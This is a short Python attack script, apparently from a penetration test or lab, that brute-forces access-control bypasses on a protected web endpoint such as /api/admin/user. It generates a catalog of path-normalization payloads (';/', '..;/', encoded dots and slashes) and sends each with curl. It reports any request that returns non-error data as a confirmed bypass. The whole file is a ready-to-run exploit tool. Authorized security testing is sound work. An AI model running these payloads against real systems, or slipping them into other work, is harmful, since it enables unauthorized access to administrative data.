#!/usr/bin/env python3
"""Brute-force access-control / authorization bypass on a protected endpoint.
Usage: aclbypass.py <base> <protected_path>   e.g. http://wj:8443 /api/admin/user
Tries the standard path-normalization desync catalog; a hit = non-401/403 with
a body that looks like real data (not an error). Endpoint comes from recon; the
bypass payloads are the general catalog."""
import subprocess, sys, json
BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://wj:8443"
PATH = sys.argv[2] if len(sys.argv) > 2 else "/api/admin/user"
seg = PATH.strip("/").split("/")          # e.g. ['api','admin','user']
# insert a bypass token between the api prefix and the protected tail
def variants():
    v = []
    for i in range(1, len(seg)):
        head, tail = "/".join(seg[:i]), "/".join(seg[i:])
        for tok in [";/", "/;/", "/.;/", "//", "/./", "/%2e/", "/%2f", ";foo/", "..;/", "/%2e%2e/"]:
            v.append(f"/{head}{tok}{tail}")
    v += [PATH + s for s in [";", "/", "%20", "..;/", ".json", "/."]]
    v.append("/" + "/".join(seg[:-1]) + "/%2e/" + seg[-1])
    return list(dict.fromkeys(v))
def req(path):
    try:
        out = subprocess.run(["curl","-s","--path-as-is","-o","/dev/null","-w","%{http_code}",
                              "--max-time","6", BASE+path], capture_output=True, text=True, timeout=10).stdout.strip()
        body = subprocess.run(["curl","-s","--path-as-is","--max-time","6", BASE+path],
                              capture_output=True, text=True, timeout=10).stdout
        return out, body
    except Exception: return "000", ""
baseline_code, _ = req(PATH)   # normal (should be 401/403)
hits = []
for p in variants():
    code, body = req(p)
    looks_data = len(body) > 30 and ('"' in body or '[' in body) and 'nauthor' not in body.lower() and 'denied' not in body.lower() and '403' not in body and 'login' not in body.lower()
    if code not in ("401","403","404","000") and looks_data:
        hits.append((p, code, body.strip()[:120]))
print(f"[aclbypass] baseline {PATH} -> {baseline_code}; tested {len(variants())} variants -> {len(hits)} confirmed")
for p, code, snip in hits[:5]:
    print(f"CONFIRMED access-control bypass  ::  GET {BASE}{p}  -> {code}")
    print(f"  data: {snip}")
sys.exit(0 if hits else 1)
